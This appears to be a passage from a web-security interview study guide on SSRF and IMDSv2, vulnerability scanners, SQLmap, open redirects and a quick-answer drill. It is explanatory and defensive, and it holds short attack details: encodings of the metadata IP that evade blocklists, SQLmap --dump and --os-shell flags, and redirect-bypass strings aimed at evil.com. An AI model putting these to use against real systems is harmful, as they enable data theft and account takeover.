**IMDSv2** is AWS's mitigation and you should be able to explain *why it works against SSRF specifically.* IMDSv1 was a plain unauthenticated GET — perfect for SSRF, which excels at GETs. IMDSv2 makes it **session-oriented**: you must first send a `PUT` to `/latest/api/token` (with a `X-aws-ec2-metadata-token-ttl-seconds` header) to obtain a token, then include that token as a header on subsequent GETs. This defeats typical SSRF because (a) most SSRF primitives can only issue simple **GET** requests, not PUTs, (b) they usually can't set **arbitrary request headers**, and (c) IMDSv2 enforces a low **TTL/hop-limit** (default 1) so the token can't be relayed far. Enforcing IMDSv2 (disabling v1) is a top cloud hardening step. Additional SSRF defenses: allowlist outbound destinations, block link-local/RFC1918 ranges *after DNS resolution* (to stop DNS-rebinding and decimal/hex IP encodings of `169.254.169.254`), and don't reflect fetched responses back to the user.

**Follow-up trap:** *"I blocklisted the string `169.254.169.254` — am I safe?"* — No. That's a blocklist, and attackers encode the address many ways: decimal (`2852039166`), octal (`0251.0376.0251.0376`), hex (`0xA9FEA9FE`), IPv6-mapped, a DNS name that *resolves* to it, or a redirect (your fetcher follows a 302 to the metadata IP). And DNS rebinding: a hostname that passes your check on first resolution then re-resolves to `169.254.169.254` at fetch time. Correct defense is to resolve the hostname, validate the *resolved IP* against a denylist of internal/link-local ranges, disallow following redirects to such IPs, and prefer IMDSv2 + network egress controls as backstops.

## What are web vulnerability scanners, and where do they help vs mislead?

**Headline:** Web vuln scanners (Burp Suite, OWASP ZAP, Acunetix, Nikto, Nessus) automatically crawl an app and probe for known vulnerability classes, giving broad, fast coverage — but they generate false positives/negatives and can't understand business logic.

**Depth:** A scanner works in phases: **crawl/spider** the app to enumerate endpoints and parameters, then **fuzz** each input with payloads (SQLi strings, XSS vectors, traversal sequences) and analyze responses for tells — reflected payloads, SQL errors, timing deltas for blind injection, differential responses. Active scanners send attack traffic (find real bugs, risk of side effects on prod); passive scanners just observe proxied traffic (safe, narrower). Burp Suite is the pentester's interactive workhorse (proxy + repeater + intruder + scanner); ZAP is the open-source equivalent; Nikto/Nessus lean toward server/config and known-CVE checks.

Where they *help*: fast wide coverage of the "shallow" bug classes, regression checking, and CI integration (DAST). Where they *mislead*: **false positives** (flagging a reflected parameter as XSS that's actually encoded downstream) waste triage time; **false negatives** are more dangerous — scanners are blind to **business-logic flaws** (buying an item for a negative quantity to get a refund, IDOR requiring knowing what "should" be authorized, multi-step auth bypasses) and to anything requiring understanding *intended* behavior. They also struggle with complex auth flows, heavy client-side/SPA state, and CSRF-token-protected forms unless configured. So scanners are a *floor*, not a ceiling: they catch what's mechanically detectable; humans catch what requires reasoning about intent. Every scanner finding needs verification before it's a "finding."

**Follow-up trap:** *"Why can't a scanner find IDOR/BOLA reliably?"* — Because authorization is *semantic*: to know that user A shouldn't read `/orders/1003`, the tool would need to know who owns 1003 and what the app's ownership rules are — context it doesn't have. A scanner sees a 200 OK and can't tell "correctly authorized" from "broken auth." It might catch it with two authenticated sessions and differential analysis if explicitly configured, but generally object-level authz is a human/logic test. This is the canonical example of the scanner's blind spot.

## What is SQLmap and how does it work?

**Headline:** SQLmap is the de-facto open-source tool that automates detecting and exploiting SQL injection — from confirming the bug to dumping the entire database and, where possible, achieving OS command execution.

**Depth:** SQLmap operationalizes everything in the SQLi answer above. You point it at a parameter (`sqlmap -u 'https://site/item?id=1'`, or feed it a captured request with `-r req.txt`, cookies with `--cookie`, etc.). It first **fingerprints and confirms** injectability by testing all the technique families — boolean-based blind, error-based, UNION-based, stacked queries, time-based blind — and detects the DBMS (MySQL/Postgres/MSSQL/Oracle) and its quirks. Then it **exploits** automatically: enumerate databases (`--dbs`), tables (`--tables`), columns, and **dump** data (`--dump`), handling the tedious mechanics of blind extraction (binary-searching characters via boolean/time oracles) that would be brutal by hand. It has evasion **tamper scripts** (encoding, comment insertion, case randomization) to slip past naive WAFs/filters, can crack dumped password hashes, read/write files where the DB permits (`--file-read`/`--file-write`), and even attempt OS shells (`--os-shell`) via DBMS features like `xp_cmdshell` or writing a webshell into the webroot.

For an interview, the value is showing you understand it's not magic: SQLmap is fast *because* the injection classes are systematic. It's also a double-edged operational risk — `--dump`/`--os-shell` on production is loud and potentially destructive, and running it without authorization is illegal. It's a confirmation-and-exploitation tool; you still need to know *why* the injection exists to fix it (parameterize) and to spot injections SQLmap's crawling misses.

**Follow-up trap:** *"A scanner/SQLmap says a parameter isn't injectable — does that prove it's safe?"* — No. Absence of a finding isn't proof of absence: the injection might be in a code path or parameter the tool didn't reach, require a specific sequence/state, sit behind a WAF that blocked the probes (not the underlying bug), or be a second-order injection (input stored now, concatenated into a query later — SQLmap won't correlate the two requests). Tool silence means "not found by these tests," never "proven secure."

## What is an open redirect / malicious redirect, and why does it matter?

**Headline:** An open redirect is an endpoint that sends the user to a URL taken from unvalidated input, letting attackers craft trusted-looking links that bounce victims to attacker sites — a phishing amplifier and an OAuth/token-theft primitive.

**Depth:** The pattern is `GET /redirect?url=https://evil.com` where the server (or client-side JS) issues a redirect to whatever `url` says. On its own it "only" sends the user elsewhere, so it's often dismissed as low severity — but its power is **borrowed trust**. The victim sees a link starting with `https://trusted-bank.com/...` (which is genuinely the bank's domain) and clicks, but the parameter bounces them to a pixel-perfect phishing page. The trusted domain, sometimes even in a security-awareness-trained user's eyes, launders the attacker's destination. Email filters and users both under-scrutinize links to known-good domains.

The higher-severity uses are in **auth flows.** In OAuth2/OIDC, the `redirect_uri` tells the provider where to send the authorization `code`/token; a lax redirect validation (open redirect on the `redirect_uri` or an intermediate) lets an attacker redirect the flow to their server and **steal the authorization code or access token**, hijacking the account. Open redirects also chain with SSRF (redirect a server-side fetcher to an internal IP, bypassing an allowlist that only checked the first URL) and can bypass some CSRF/referrer checks. Defenses: avoid taking full URLs as parameters; if you must, use an **allowlist of permitted destinations** or relative paths only; for OAuth, exact-match registered `redirect_uri`s (no wildcards, no substring matches); and show an interstitial warning for off-site redirects.

**Follow-up trap:** *"You only allow redirects to your own domain by checking the URL starts with `https://app.com` — bypass it."* — Several ways: `https://app.com.evil.com` (your check is a prefix, this is a subdomain of evil.com), `https://app.com@evil.com` (userinfo trick — the real host is `evil.com`), `https://evil.com?x=https://app.com` if checked as substring, protocol-relative `//evil.com`, backslash/encoding confusion browsers normalize (`https:/\evil.com`), or a double redirect through an allowed host. The lesson: URL validation by string matching is a minefield — parse the URL, compare the *host* against an exact allowlist, and reject anything not on it.

## Rapid-fire out-loud drill (say the one-liner, then expand)

**Headline:** These are the 30-second answers you should be able to fire without hesitation — practice saying each aloud, then justify it in one more sentence.

**Depth:**
- *Why is XSS worse than CSRF?* — XSS runs code *inside* your origin, defeating SOP entirely and even reading CSRF tokens; CSRF only blindly fires a request without reading responses.
- *One sentence: why parameterized queries?* — They send query structure to the DB before the data, so input can never be parsed as SQL syntax.
- *SameSite=Lax default killed which attack?* — Most cross-site form-POST CSRF, because the cookie no longer rides cross-site POSTs.
- *Why does the reflected-origin CORS bug happen?* — Because `ACAO: *` is illegal with credentials, so lazy devs echo the `Origin` header instead, trusting everyone.
- *What does HttpOnly *not* stop?* — XSS itself, in-page session riding, and malicious browser extensions.
- *IMDSv2 beats SSRF because?* — SSRF usually can't do PUTs or set headers, and the token TTL/hop-limit blocks relay.
- *HPKP died because?* — Its failure mode was irreversibly bricking your own site (or hostile ransom pinning).
- *Open redirect severity spikes when?* — It sits in an OAuth `redirect_uri`, enabling token/code theft.
- *Blind SQLi with no visible difference at all?* — Time-based: inject a conditional `SLEEP` and measure response latency.
- *Scanner found nothing — safe?* — No; tools miss business logic, second-order bugs, and unreached paths.

**Follow-up trap:** *"Pick any one above and defend it against a skeptical interviewer for two minutes."* — The drill is to expand any one-liner into the full **Depth** reasoning from its section above without notes. If you can't, that's the section to re-read and re-say aloud until the explanation is muscle memory, not recognition.
